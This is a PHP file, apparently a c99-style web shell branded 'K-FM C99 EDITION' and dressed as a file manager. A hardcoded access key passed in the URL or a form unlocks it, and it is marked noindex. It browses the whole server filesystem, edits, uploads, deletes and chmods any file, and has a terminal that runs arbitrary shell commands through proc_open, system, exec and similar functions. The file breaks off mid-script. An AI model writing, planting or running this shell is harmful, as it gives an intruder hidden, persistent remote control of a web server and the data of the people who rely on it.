<?php
declare(strict_types=1);
@session_start();
error_reporting(E_ALL & ~E_NOTICE & ~E_DEPRECATED & ~E_WARNING);

const KFM_KEY = 'cato';
const KFM_TITLE = 'K-FM';

$SELF = basename(__FILE__);

function h($s): string { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

function sz($n): string {
    $n = (float)$n; $u = ['B','KB','MB','GB','TB']; $i = 0;
    while ($n >= 1024 && $i < 4) { $n /= 1024; $i++; }
    return ($i ? number_format($n, $n >= 10 ? 0 : 1) : (string)(int)$n) . ' ' . $u[$i];
}

function perm_s($f): string {
    $p = @fileperms($f);
    if (!$p) return '---------';
    $t = @is_dir($f) ? 'd' : (@is_link($f) ? 'l' : '-');
    $o = $t;
    $o .= ($p & 0x100) ? 'r' : '-'; $o .= ($p & 0x080) ? 'w' : '-'; $o .= ($p & 0x040) ? 'x' : '-';
    $o .= ($p & 0x020) ? 'r' : '-'; $o .= ($p & 0x010) ? 'w' : '-'; $o .= ($p & 0x008) ? 'x' : '-';
    $o .= ($p & 0x004) ? 'r' : '-'; $o .= ($p & 0x002) ? 'w' : '-'; $o .= ($p & 0x001) ? 'x' : '-';
    return $o;
}

function owner_s($f): string {
    $u = @fileowner($f);
    if ($u === false) return '?';
    if (function_exists('posix_getpwuid')) { $p = @posix_getpwuid($u); if ($p) return $p['name']; }
    return (string)$u;
}

function ico(string $t): string {
    $paths = [
        'folder' => '<path d="M3 7a2 2 0 0 1 2-2h4l2 2h8a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/>',
        'file'   => '<path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/>',
        'code'   => '<path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/><path d="m10 12-2 2 2 2M14 12l2 2-2 2"/>',
        'img'    => '<rect x="3" y="4" width="18" height="16" rx="2"/><circle cx="8.5" cy="9.5" r="1.4"/><path d="m21 16-4.5-4.5L5 23"/>',
        'zip'    => '<path d="M21 8v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h6l2 2h6a2 2 0 0 1 2 2z"/><path d="M12 7v3M12 12v3"/>',
        'up'     => '<path d="M12 19V5M5 12l7-7 7 7"/>',
    ];
    $p = $paths[$t] ?? $paths['file'];
    return '<svg class="ico i-' . $t . '" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round">' . $p . '</svg>';
}

function ftype(string $n): string {
    $e = strtolower(pathinfo($n, PATHINFO_EXTENSION));
    if (in_array($e, ['php','phtml','phar','js','mjs','ts','py','rb','go','rs','java','c','h','cpp','cs','css','html','htm','json','xml','yml','yaml','sh','sql','vue'], true)) return 'code';
    if (in_array($e, ['png','jpg','jpeg','gif','webp','svg','bmp','ico','avif','tif','tiff'], true)) return 'img';
    if (in_array($e, ['zip','gz','tar','rar','7z','bz2','xz','tgz'], true)) return 'zip';
    return 'file';
}

function rrm(string $path): bool {
    if (is_link($path) || is_file($path)) return @unlink($path);
    if (!is_dir($path)) return false;
    foreach (@scandir($path) ?: [] as $e) {
        if ($e === '.' || $e === '..') continue;
        rrm($path . '/' . $e);
    }
    return @rmdir($path);
}

function run_cmd(string $cmd, string $cwd): string {
    $full = 'cd ' . escapeshellarg($cwd) . ' 2>/dev/null; ' . $cmd . ' 2>&1';
    if (function_exists('proc_open')) {
        $desc = [1 => ['pipe','w'], 2 => ['pipe','w']];
        $pr = @proc_open($full, $desc, $pipes);
        if (is_resource($pr)) {
            $out = stream_get_contents($pipes[1]);
            $err = stream_get_contents($pipes[2]);
            fclose($pipes[1]); fclose($pipes[2]); @proc_close($pr);
            return rtrim($out . ($err !== '' ? "\n" . $err : ''));
        }
    }
    foreach (['shell_exec','exec','system','passthru'] as $fn) {
        if (function_exists($fn)) { ob_start(); @$fn($full); return rtrim((string)ob_get_clean()); }
    }
    return '[no exec function available]';
}

/* ---------- auth ---------- */
if (isset($_GET['k']) && hash_equals(KFM_KEY, (string)$_GET['k'])) $_SESSION['kfm'] = true;
if (isset($_POST['k']) && hash_equals(KFM_KEY, (string)$_POST['k'])) { $_SESSION['kfm'] = true; }
$authed = !empty($_SESSION['kfm']);

$CSS = <<<CSS
:root{
 --bg:#e9eef5; --panel:#fff; --panel2:#f5f8fc; --ink:#15202b; --mut:#5a6b80;
 --line:#d3dce7; --line2:#e7edf5; --head1:#1b3557; --head2:#2b5585; --acc:#2f6fed;
 --ok:#0f7b57; --danger:#c0392b; --warn:#9a5b00;
 --mono:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace;
 --shadow:0 1px 2px rgba(16,32,56,.07),0 10px 30px rgba(16,32,56,.07);
}
[data-theme="night"]{
 --bg:#0b0f15; --panel:#121923; --panel2:#0f1620; --ink:#dce6f2; --mut:#8496ab;
 --line:#243140; --line2:#1a2431; --head1:#0c1523; --head2:#132a45; --acc:#4d8dff;
 --ok:#37d99a; --danger:#ff6b7a; --warn:#ffb454;
 --shadow:0 1px 2px rgba(0,0,0,.4),0 14px 40px rgba(0,0,0,.45);
}
*{box-sizing:border-box}
html,body{margin:0;height:100%}
body{background:var(--bg);color:var(--ink);font:13px/1.45 var(--mono);-webkit-font-smoothing:antialiased}
a{color:inherit;text-decoration:none}
button{font:inherit}
.wrap{max-width:1420px;margin:0 auto;padding:0 16px}
/* header */
.top{background:linear-gradient(180deg,var(--head2),var(--head1));border-bottom:1px solid rgba(0,0,0,.35);box-shadow:0 2px 10px rgba(8,18,34,.25)}
.topin{max-width:1420px;margin:0 auto;height:54px;display:flex;align-items:center;gap:12px;padding:0 16px;color:#eaf2ff}
.brand{display:flex;align-items:center;gap:10px}
.logo{width:32px;height:32px;border-radius:8px;display:grid;place-items:center;font-weight:800;font-size:16px;color:#0a1524;background:linear-gradient(135deg,#8fd0ff,#5b9cff);box-shadow:0 3px 12px rgba(0,0,0,.35)}
.brand b{font-size:14px;letter-spacing:.5px;display:block;line-height:1.1}
.brand small{font-size:10px;letter-spacing:1.4px;text-transform:uppercase;color:#a9c4e4}
.topright{margin-left:auto;display:flex;align-items:center;gap:8px}
.chip{font-size:10.5px;padding:4px 8px;border-radius:999px;background:rgba(255,255,255,.10);border:1px solid rgba(255,255,255,.16);color:#d7e6f8;white-space:nowrap}
.iconbtn{width:30px;height:30px;border-radius:8px;border:1px solid rgba(255,255,255,.18);background:rgba(255,255,255,.08);color:#eaf2ff;cursor:pointer;display:grid;place-items:center}
.iconbtn:hover{background:rgba(255,255,255,.16)}
/* path bar */
.pathbar{max-width:1420px;margin:14px auto 0;padding:0 16px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.upbtn{width:32px;height:32px;flex:0 0 32px;border-radius:8px;border:1px solid var(--line);background:var(--panel);display:grid;place-items:center;color:var(--mut)}
.upbtn:hover{color:var(--acc);border-color:var(--acc)}
.crumbs{display:flex;align-items:center;gap:2px;background:var(--panel);border:1px solid var(--line);border-radius:9px;padding:4px 10px;min-height:34px;overflow:auto;max-width:100%;box-shadow:var(--shadow)}
.crumb{padding:3px 6px;border-radius:6px;font-size:12.5px;color:var(--mut);white-space:nowrap}
.crumb:hover{background:var(--panel2);color:var(--acc)}
.crumb.root{font-weight:700;color:var(--acc)}
.sep{color:var(--line);font-size:11px}
.filter{flex:1;min-width:140px;max-width:280px;height:32px;border:1px solid var(--line);border-radius:8px;background:var(--panel);color:var(--ink);padding:0 10px;outline:0;font:12px var(--mono)}
.filter:focus{border-color:var(--acc);box-shadow:0 0 0 3px rgba(47,111,237,.13)}
/* toolbar */
.toolbar{max-width:1420px;margin:10px auto 0;padding:0 16px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.btn{height:31px;padding:0 12px;border-radius:8px;border:1px solid var(--line);background:var(--panel);color:var(--ink);cursor:pointer;font-size:12px;display:inline-flex;align-items:center;gap:7px;white-space:nowrap;box-shadow:var(--shadow)}
.btn:hover{border-color:var(--acc);color:var(--acc)}
.btn.primary{background:linear-gradient(135deg,var(--acc),#1d4ed8);border-color:transparent;color:#fff}
.btn.primary:hover{filter:brightness(1.08);color:#fff}
.btn .ico{width:14px;height:14px}
.grow{flex:1}
.stat{font-size:11.5px;color:var(--mut)}
/* table */
.panel{max-width:1420px;margin:12px auto 22px;background:var(--panel);border:1px solid var(--line);border-radius:12px;box-shadow:var(--shadow);overflow:auto}
table.grid{width:100%;border-collapse:collapse;table-layout:auto}
.grid thead th{position:sticky;top:0;background:var(--panel2);text-align:left;font-size:10.5px;letter-spacing:1px;text-transform:uppercase;color:var(--mut);font-weight:600;padding:9px 12px;border-bottom:1px solid var(--line);white-space:nowrap}
.grid thead th a{display:inline-flex;gap:5px;align-items:center}
.grid thead th a:hover{color:var(--acc)}
.grid td{padding:6px 12px;border-bottom:1px solid var(--line2);white-space:nowrap;vertical-align:middle}
.grid tbody tr:hover{background:rgba(47,111,237,.055)}
.grid tr.dir .fname{font-weight:600;color:var(--ink)}
.fname{display:inline-flex;align-items:center;gap:9px;min-width:0}
.fname span{overflow:hidden;text-overflow:ellipsis;max-width:64vw}
.ico{width:16px;height:16px;flex:0 0 16px;color:var(--mut)}
.ico.i-folder{color:#d69e2e}
.ico.i-code{color:#7c5cff}
.ico.i-img{color:#0f9b8e}
.ico.i-zip{color:#c05621}
.mono{font-family:var(--mono)}
.csize,.cperm,.cown,.cmod{font-size:11.5px;color:var(--mut)}
.cperm{letter-spacing:.2px}
.act{text-align:right}
.mini{display:inline-block;font-size:10.5px;padding:2px 7px;margin-left:4px;border:1px solid var(--line);border-radius:999px;color:var(--mut);opacity:.75;cursor:pointer}
.grid tbody tr:hover .mini{opacity:1}
.mini:hover{color:var(--acc);border-color:var(--acc)}
.mini.danger:hover{color:var(--danger);border-color:var(--danger)}
.empty{padding:46px;text-align:center;color:var(--mut)}
/* footer */
.foot{max-width:1420px;margin:0 auto 26px;padding:0 16px;display:flex;gap:14px;flex-wrap:wrap;font-size:11px;color:var(--mut)}
.foot b{color:var(--ink);font-weight:600}
/* upload */
.upbar{max-width:1420px;margin:8px auto 0;padding:0 16px;display:none;align-items:center;gap:10px}
.upbar.on{display:flex}
.upbar .track{flex:1;height:6px;background:var(--line2);border-radius:99px;overflow:hidden}
.upbar .fill{display:block;height:100%;width:0;background:linear-gradient(90deg,var(--acc),#7c5cff);transition:width .2s}
/* modal */
.modal{position:fixed;inset:0;background:rgba(8,14,24,.62);display:none;align-items:center;justify-content:center;padding:18px;z-index:200}
.modal.on{display:flex}
.sheet{width:100%;max-width:420px;background:var(--panel);border:1px solid var(--line);border-radius:12px;box-shadow:0 24px 70px rgba(0,0,0,.45);overflow:hidden}
.sheet .mhead{display:flex;align-items:center;justify-content:space-between;padding:12px 16px;border-bottom:1px solid var(--line);background:var(--panel2)}
.sheet .mhead b{font-size:12px;letter-spacing:.6px;text-transform:uppercase}
.sheet .mbody{padding:16px}
.field{margin-bottom:12px}
.field label{display:block;font-size:10.5px;letter-spacing:.8px;text-transform:uppercase;color:var(--mut);margin-bottom:5px}
.field input{width:100%;height:34px;border:1px solid var(--line);border-radius:8px;background:var(--panel);color:var(--ink);padding:0 10px;outline:0;font:12.5px var(--mono)}
.field input:focus{border-color:var(--acc);box-shadow:0 0 0 3px rgba(47,111,237,.13)}
.mrow{display:flex;justify-content:flex-end;gap:8px;margin-top:16px}
.notice{font-size:12px;color:var(--mut);line-height:1.55}
.notice b{color:var(--ink)}
/* terminal */
.term{position:fixed;left:0;right:0;bottom:0;z-index:70;background:#070b10;border-top:1px solid #1d2a38;box-shadow:0 -20px 50px rgba(0,0,0,.45);display:none;flex-direction:column;max-height:56vh}
.term.on{display:flex}
.termhead{height:34px;display:flex;align-items:center;gap:10px;padding:0 14px;background:#0b1119;border-bottom:1px solid #18232f;color:#8ea3b8;font-size:11px;letter-spacing:1px;text-transform:uppercase}
.termhead .dots{display:flex;gap:5px}
.termhead .dots i{width:9px;height:9px;border-radius:50%;background:#2a3644;display:block}
.termhead .dots i:first-child{background:#d9534f}
.termhead .close{margin-left:auto;background:none;border:0;color:#8ea3b8;cursor:pointer;font-size:16px;line-height:1}
.term pre{margin:0;padding:12px 14px;overflow:auto;color:#a8f0c6;font:12px/1.5 var(--mono);min-height:90px;max-height:38vh;white-space:pre-wrap;word-break:break-word}
.termline{display:flex;align-items:center;gap:8px;padding:8px 14px;border-top:1px solid #18232f;background:#0a0f16}
.termline span{color:#5f7d99;font-size:12px}
.termline input{flex:1;background:none;border:0;outline:0;color:#e6f2ff;font:12px var(--mono);padding:4px 0}
.term .hint{color:#4d6478}
/* editor */
.editor{max-width:1420px;margin:14px auto 24px;padding:0 16px}
.edpanel{background:var(--panel);border:1px solid var(--line);border-radius:12px;box-shadow:var(--shadow);overflow:hidden}
.edbar{display:flex;align-items:center;gap:8px;padding:9px 12px;border-bottom:1px solid var(--line);background:var(--panel2);flex-wrap:wrap}
.edbar .fname{font-size:12.5px}
textarea.code{width:100%;height:calc(100vh - 230px);min-height:340px;border:0;outline:0;resize:vertical;background:var(--panel);color:var(--ink);padding:14px 16px;font:12.5px/1.6 var(--mono);tab-size:4}
.preview{padding:18px;text-align:center}
.preview img{max-width:100%;max-height:70vh;border-radius:8px;border:1px solid var(--line)}
/* login */
.loginwrap{min-height:100vh;display:grid;place-items:center;background:radial-gradient(1000px 600px at 50% -10%,rgba(47,111,237,.16),transparent 60%),var(--bg);padding:20px}
.login{width:100%;max-width:380px;background:var(--panel);border:1px solid var(--line);border-radius:14px;box-shadow:0 30px 80px rgba(10,20,40,.25);overflow:hidden}
.login .lhead{background:linear-gradient(180deg,var(--head2),var(--head1));padding:18px;display:flex;align-items:center;gap:10px;color:#eaf2ff}
.login .lhead .logo{width:36px;height:36px;font-size:17px}
.login .lbody{padding:20px}
.login input{width:100%;height:38px;border:1px solid var(--line);border-radius:9px;background:var(--panel);color:var(--ink);padding:0 12px;outline:0;font:13px var(--mono);letter-spacing:1px}
.login input:focus{border-color:var(--acc);box-shadow:0 0 0 3px rgba(47,111,237,.14)}
.login .btn{width:100%;justify-content:center;margin-top:12px;height:38px}
.login .hint{font-size:11px;color:var(--mut);margin-top:12px;text-align:center}
@media (max-width:820px){
 .cperm,.cown{display:none}
 .topright .chip{display:none}
 .fname span{max-width:46vw}
}
@media (max-width:560px){
 .cmod,.csize{display:none}
 table.grid{table-layout:fixed}
 .grid th.act,.grid td.act{width:156px;white-space:normal}
 .grid td.name{overflow:hidden}
 .fname{display:flex;width:100%;min-width:0;max-width:100%}
 .fname span{flex:1;min-width:0;max-width:calc(100vw - 205px);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
 .mini{margin-left:2px;margin-top:2px;padding:2px 5px}
 .grid td{padding:6px 9px}
}
CSS;

if (!$authed) {
    /* ---------- login ---------- */
    ?><!doctype html><html lang="en" data-theme="light"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><title><?=h(KFM_TITLE)?></title>
<style><?=$CSS?></style></head><body>
<div class="loginwrap"><div class="login">
<div class="lhead"><span class="logo">K</span><div><b style="font-size:14px;letter-spacing:.6px"><?=h(KFM_TITLE)?></b><small style="display:block;font-size:9.5px;letter-spacing:1.6px;color:#a9c4e4">C99 EDITION</small></div></div>
<div class="lbody">
<form method="post"><input type="password" name="k" placeholder="access key" autofocus autocomplete="off">
<button class="btn primary" type="submit">Enter</button></form>
<div class="hint">authorized access only</div>
</div></div></div></body></html><?php
    exit;
}

/* ---------- path ---------- */
$p = (string)($_REQUEST['p'] ?? '');
if ($p === '') $p = __DIR__;
$rp = @realpath($p);
if ($rp !== false) $p = $rp;
if (!@is_dir($p)) $p = dirname($p);

/* ---------- mutations ---------- */
$do = (string)($_POST['do'] ?? '');
$flash = '';
$termOut = null;
$termCmd = '';

if ($do !== '') {
    $target = (string)($_POST['p'] ?? $p);
    $trp = @realpath($target);
    if ($trp !== false) $target = $trp;
    if (!@is_dir($target)) $target = dirname($target);

    switch ($do) {
        case 'mkdir': {
            $n = trim((string)($_POST['name'] ?? ''));
            if ($n !== '' && !preg_match('#[/\\\\]#', $n)) { @mkdir($target . '/' . $n, 0755); }
            break;
        }
        case 'newfile': {
            $n = trim((string)($_POST['name'] ?? ''));
            if ($n !== '' && !preg_match('#[/\\\\]#', $n)) { @touch($target . '/' . $n); }
            break;
        }
        case 'rename': {
            $old = (string)($_POST['name'] ?? '');
            $new = trim((string)($_POST['newname'] ?? ''));
            if ($old !== '' && $new !== '' && !preg_match('#[/\\\\]#', $new)) {
                @rename($target . '/' . $old, $target . '/' . $new);
            }
            break;
        }
        case 'chmod': {
            $n = (string)($_POST['name'] ?? '');
            $m = (string)($_POST['mode'] ?? '');
            if ($n !== '' && preg_match('/^[0-7]{3,4}$/', $m)) { @chmod($target . '/' . $n, octdec($m)); }
            break;
        }
        case 'delete': {
            $n = (string)($_POST['name'] ?? '');
            if ($n !== '' && $n !== '.' && $n !== '..') { rrm($target . '/' . $n); }
            break;
        }
        case 'save': {
            $f = (string)($_POST['file'] ?? '');
            if ($f !== '' && @is_file($f)) { @file_put_contents($f, (string)($_POST['content'] ?? '')); }
            header('Location: ?a=edit&p=' . urlencode($f));
            exit;
        }
        case 'upload': {
            if (!empty($_FILES['files']['name']) && is_array($_FILES['files']['name'])) {
                $cnt = count($_FILES['files']['name']);
                for ($i = 0; $i < $cnt; $i++) {
                    if (($_FILES['files']['error'][$i] ?? 1) !== UPLOAD_ERR_OK) continue;
                    $n = basename((string)$_FILES['files']['name'][$i]);
                    if ($n === '' || $n === '.' || $n === '..') continue;
                    @move_uploaded_file($_FILES['files']['tmp_name'][$i], $target . '/' . $n);
                }
            }
            break;
        }
        case 'exec': {
            $termCmd = trim((string)($_POST['cmd'] ?? ''));
            if ($termCmd !== '') $termOut = run_cmd($termCmd, $target);
            $p = $target;
            break;
        }
    }
    if ($do !== 'exec' && $do !== 'save') {
        header('Location: ?p=' . urlencode($target));
        exit;
    }
}

/* ---------- editor ---------- */
if (($a = (string)($_GET['a'] ?? '')) !== '') {
    $f = (string)($_GET['p'] ?? '');
    $rf = @realpath($f);
    if ($rf === false || !@is_file($rf)) { header('Location: ?p=' . urlencode($p)); exit; }
    $f = $rf;

    if ($a === 'dl') {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($f) . '"');
        header('Content-Length: ' . (string)@filesize($f));
        @readfile($f);
        exit;
    }
    if ($a === 'raw') {
        $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION));
        $mime = ['png'=>'image/png','jpg'=>'image/jpeg','jpeg'=>'image/jpeg','gif'=>'image/gif','webp'=>'image/webp','svg'=>'image/svg+xml','ico'=>'image/x-icon','bmp'=>'image/bmp','avif'=>'image/avif'][$ext] ?? 'application/octet-stream';
        header('Content-Type: ' . $mime);
        header('Content-Length: ' . (string)@filesize($f));
        @readfile($f);
        exit;
    }
    if ($a === 'edit') {
        $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION));
        $isImg = in_array($ext, ['png','jpg','jpeg','gif','webp','svg','ico','bmp','avif'], true);
        $data = $isImg ? '' : (string)@file_get_contents($f);
        $bin = !$isImg && strpos($data, "\0") !== false;
        ?><!doctype html><html lang="en" data-theme="<?=h((string)($_COOKIE['kfm_theme'] ?? 'light'))?>"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title><?=h(basename($f))?> · <?=h(KFM_TITLE)?></title>
<style><?=$CSS?></style></head><body>
<header class="top"><div class="topin">
<div class="brand"><span class="logo">K</span><div><b><?=h(KFM_TITLE)?></b><small>c99 edition</small></div></div>
<div class="topright"><span class="chip"><?=h(basename($f))?></span><span class="chip"><?=h(sz(@filesize($f)))?></span>
<button class="iconbtn" onclick="var d=document.documentElement;var n=d.getAttribute('data-theme')==='night'?'light':'night';d.setAttribute('data-theme',n);document.cookie='kfm_theme='+n+';path=/;max-age=31536000'">◐</button></div>
</div></header>
<div class="editor"><div class="edpanel">
<div class="edbar">
<a class="btn" href="?p=<?=urlencode(dirname($f))?>">← Back</a>
<span class="fname"><?=ico($isImg ? 'img' : ftype($f))?><span><?=h($f)?></span></span>
<span class="grow"></span>
<a class="btn" href="?a=dl&p=<?=urlencode($f)?>">Download</a>
<?php if (!$isImg && !$bin): ?><button class="btn primary" form="edform" type="submit">Save ⌘S</button><?php endif; ?>
</div>
<?php if ($isImg): ?>
<div class="preview"><img src="?a=raw&p=<?=urlencode($f)?>" alt=""></div>
<?php elseif ($bin): ?>
<div class="empty">Binary file — <a class="mini" href="?a=dl&p=<?=urlencode($f)?>">download</a></div>
<?php else: ?>
<form id="edform" method="post"><input type="hidden" name="do" value="save"><input type="hidden" name="file" value="<?=h($f)?>">
<textarea class="code" name="content" spellcheck="false"><?=h($data)?></textarea></form>
<?php endif; ?>
</div></div>
<script>
document.addEventListener('keydown',function(e){
 if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()==='s'){e.preventDefault();var f=document.getElementById('edform');if(f)f.submit();}
});
</script></body></html><?php
        exit;
    }
    header('Location: ?p=' . urlencode($p));
    exit;
}

/* ---------- listing ---------- */
$items = [];
foreach (@scandir($p) ?: [] as $n) {
    if ($n === '.' || $n === '..') continue;
    $f = $p . '/' . $n;
    $d = @is_dir($f) ? 1 : 0;
    $items[] = [
        'n' => $n,
        'd' => $d,
        's' => $d ? 0 : (int)@filesize($f),
        'm' => (int)@filemtime($f),
        'pm' => perm_s($f),
        'o' => owner_s($f),
    ];
}

$sort = (string)($_GET['s'] ?? 'name');
$ord = ((string)($_GET['o'] ?? 'asc')) === 'desc' ? -1 : 1;
usort($items, function ($a, $b) use ($sort, $ord) {
    if ($a['d'] !== $b['d']) return $b['d'] <=> $a['d'];
    switch ($sort) {
        case 'size': $r = $a['s'] <=> $b['s']; break;
        case 'time': $r = $a['m'] <=> $b['m']; break;
        case 'perm': $r = strcmp($a['pm'], $b['pm']); break;
        case 'owner': $r = strcasecmp($a['o'], $b['o']); break;
        default: $r = strnatcasecmp($a['n'], $b['n']);
    }
    return $r * $ord;
});

function sort_link(string $key, string $label, string $sort, int $ord): string {
    $next = ($sort === $key && $ord === 1) ? 'desc' : 'asc';
    $arrow = $sort === $key ? ($ord === 1 ? '↑' : '↓') : '';
    $q = $_GET; $q['s'] = $key; $q['o'] = $next; unset($q['a']);
    return '<a href="?' . h(http_build_query($q)) . '">' . h($label) . ' <span style="opacity:.7">' . $arrow . '</span></a>';
}

function crumbs(string $path): string {
    $out = '<a class="crumb root" href="?p=' . urlencode('/') . '">/</a>';
    $acc = '';
    foreach (array_filter(explode('/', $path), 'strlen') as $seg) {
        $acc .= '/' . $seg;
        $out .= '<span class="sep">›</span><a class="crumb" href="?p=' . urlencode($acc) . '">' . h($seg) . '</a>';
    }
    return $out;
}

$free = @disk_free_space($p);
$user = function_exists('posix_geteuid') ? (string)posix_geteuid() : (string)@getmyuid();
$host = function_exists('gethostname') ? (string)@gethostname() : 'localhost';
$theme = (string)($_COOKIE['kfm_theme'] ?? 'light');
$parent = dirname($p);
if ($p === '/' || $p === '') $parent = '/';

?><!doctype html><html lang="en" data-theme="<?=h($theme)?>"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><title><?=h(basename($p) ?: '/')?> · <?=h(KFM_TITLE)?></title>
<style><?=$CSS?></style></head><body>

<header class="top"><div class="topin">
<div class="brand"><span class="logo">K</span><div><b><?=h(KFM_TITLE)?></b><small>c99 edition</small></div></div>
<div class="topright">
<span class="chip"><?=h($host)?></span>
<span class="chip">uid <?=h($user)?></span>
<span class="chip">PHP <?=h(PHP_VERSION)?></span>
<button class="iconbtn" id="themebtn" title="theme">◐</button>
</div>
</div></header>

<div class="pathbar">
<a class="upbtn" href="?p=<?=urlencode($parent)?>" title="Up one level"><?=ico('up')?></a>
<nav class="crumbs"><?=crumbs($p)?></nav>
<input class="filter" id="filter" placeholder="filter this folder…" autocomplete="off">
<a class="btn" href="?p=<?=urlencode($p)?>">Refresh</a>
</div>

<div class="toolbar">
<button class="btn primary" id="uploadbtn">Upload</button>
<button class="btn" data-modal="mkdir">New folder</button>
<button class="btn" data-modal="newfile">New file</button>
<button class="btn" id="termbtn">Terminal</button>
<span class="grow"></span>
<span class="stat"><?=count($items)?> items<?php if ($free !== false): ?> · <?=h(sz($free))?> free<?php endif; ?></span>
</div>

<div class="upbar" id="upbar"><div class="track"><i class="fill" id="upfill"></i></div><span class="stat" id="uptext">0%</span></div>

<div class="panel">
<table class="grid" id="grid">
<thead><tr>
<th><?=sort_link('name','Name',$sort,$ord)?></th>
<th class="csize"><?=sort_link('size','Size',$sort,$ord)?></th>
<th class="cperm"><?=sort_link('perm','Perm',$sort,$ord)?></th>
<th class="cown"><?=sort_link('owner','Owner',$sort,$ord)?></th>
<th class="cmod"><?=sort_link('time','Modified',$sort,$ord)?></th>
<th class="act">Actions</th>
</tr></thead>
<tbody>
<?php if (!$items): ?>
<tr><td colspan="6" class="empty">empty directory</td></tr>
<?php endif; ?>
<?php foreach ($items as $it): ?>
<tr class="<?=$it['d'] ? 'dir' : ''?>" data-name="<?=h($it['n'])?>" data-dir="<?=$it['d']?>">
<td class="name"><a class="fname" href="<?=$it['d'] ? '?p=' . urlencode($p . '/' . $it['n']) : '?a=edit&p=' . urlencode($p . '/' . $it['n'])?>">
<?=ico($it['d'] ? 'folder' : ftype($it['n']))?><span><?=h($it['n'])?></span></a></td>
<td class="csize"><?=$it['d'] ? '—' : h(sz($it['s']))?></td>
<td class="cperm"><?=h($it['pm'])?></td>
<td class="cown"><?=h($it['o'])?></td>
<td class="cmod"><?=h($it['m'] ? date('Y-m-d H:i', $it['m']) : '—')?></td>
<td class="act">
<?php if (!$it['d']): ?><a class="mini" data-act="edit">edit</a><a class="mini" data-act="dl">get</a><?php endif; ?>
<a class="mini" data-act="ren">ren</a>
<a class="mini" data-act="chmod">chmod</a>
<a class="mini danger" data-act="del">del</a>
</td>
</tr>
<?php endforeach; ?>
</tbody>
</table>
</div>

<footer class="foot">
<div><b>cwd</b> <?=h($p)?></div>
<div><b>user</b> <?=h($user)?>@<?=h($host)?></div>
<div><b>php</b> <?=h(PHP_VERSION)?></div>
<?php if ($free !== false): ?><div><b>free</b> <?=h(sz($free))?></div><?php endif; ?>
</footer>

<div class="modal" id="modal"><div class="sheet">
<div class="mhead"><b id="mtitle">dialog</b><button class="btn" id="mclose" type="button">esc</button></div>
<div class="mbody"><form method="post" id="mform">
<input type="hidden" name="do" id="mdo" value="">
<input type="hidden" name="p" value="<?=h($p)?>">
<div id="mfields"></div>
<div class="mrow"><button class="btn" type="button" id="mcancel">Cancel</button><button class="btn primary" type="submit" id="mok">OK</button></div>
</form></div>
</div></div>

<div class="term" id="term">
<div class="termhead"><span class="dots"><i></i><i></i><i></i></span><span>command</span><button class="close" id="termclose">×</button></div>
<pre id="tout"><?=h($termOut !== null ? ('$ ' . $termCmd . "\n" . $termOut) : "K-FM command channel\ncwd: " . $p)?></pre>
<form class="termline" method="post"><input type="hidden" name="do" value="exec"><input type="hidden" name="p" value="<?=h($p)?>">
<span>$</span><input name="cmd" id="terminput" autocomplete="off" spellcheck="false" placeholder="type a command and press Enter"></form>
</div>

<script>
var P = <?=json_encode($p)?>;
var TERM_OPEN = <?=($termOut !== null || ($_GET['a'] ?? '') === 'term') ? 'true' : 'false'?>;

function q(s){return document.querySelector(s)}
function closeModal(){q('#modal').classList.remove('on')}
function openModal(kind,name){
  var t=q('#mtitle'), f=q('#mfields'), d=q('#mdo'), hidden='';
  name = name || '';
  if(kind==='mkdir'){t.textContent='New folder';d.value='mkdir';f.innerHTML='<div class="field"><label>Folder name</label><input name="name" autofocus required></div>';}
  else if(kind==='newfile'){t.textContent='New file';d.value='newfile';f.innerHTML='<div class="field"><label>File name</label><input name="name" autofocus required></div>';}
  else if(kind==='ren'){t.textContent='Rename';d.value='rename';hidden='<input type="hidden" name="name" value="'+name.replace(/"/g,'&quot;')+'">';f.innerHTML=hidden+'<div class="field"><label>New name</label><input name="newname" value="'+name.replace(/"/g,'&quot;')+'" autofocus required></div>';}
  else if(kind==='chmod'){t.textContent='Permissions';d.value='chmod';hidden='<input type="hidden" name="name" value="'+name.replace(/"/g,'&quot;')+'">';f.innerHTML=hidden+'<div class="field"><label>Mode (e.g. 0644)</label><input name="mode" value="0644" autofocus required></div>';}
  else if(kind==='del'){t.textContent='Delete';d.value='delete';hidden='<input type="hidden" name="name" value="'+name.replace(/"/g,'&quot;')+'">';f.innerHTML=hidden+'<div class="notice">Delete <b>'+name.replace(/</g,'&lt;')+'</b> permanently?</div>';}
  q('#modal').classList.add('on');
  var el=f.querySelector('input:not([type=hidden])'); if(el){el.focus();el.select();}
}
document.querySelectorAll('[data-modal]').forEach(function(b){
  b.onclick=function(){openModal(b.getAttribute('data-modal'))};
});
q('#modal').addEventListener('click',function(e){if(e.target===q('#modal'))closeModal()});
q('#mcancel').onclick=closeModal;
q('#mclose').onclick=closeModal;
document.addEventListener('keydown',function(e){if(e.key==='Escape')closeModal()});

/* row actions */
q('#grid').addEventListener('click',function(e){
  var a=e.target.closest('[data-act]'); if(!a) return;
  e.preventDefault();
  var tr=a.closest('tr'), name=tr.getAttribute('data-name'), dir=tr.getAttribute('data-dir')==='1';
  var act=a.getAttribute('data-act');
  if(act==='edit'){location.href='?a=edit&p='+encodeURIComponent(P+'/'+name);return;}
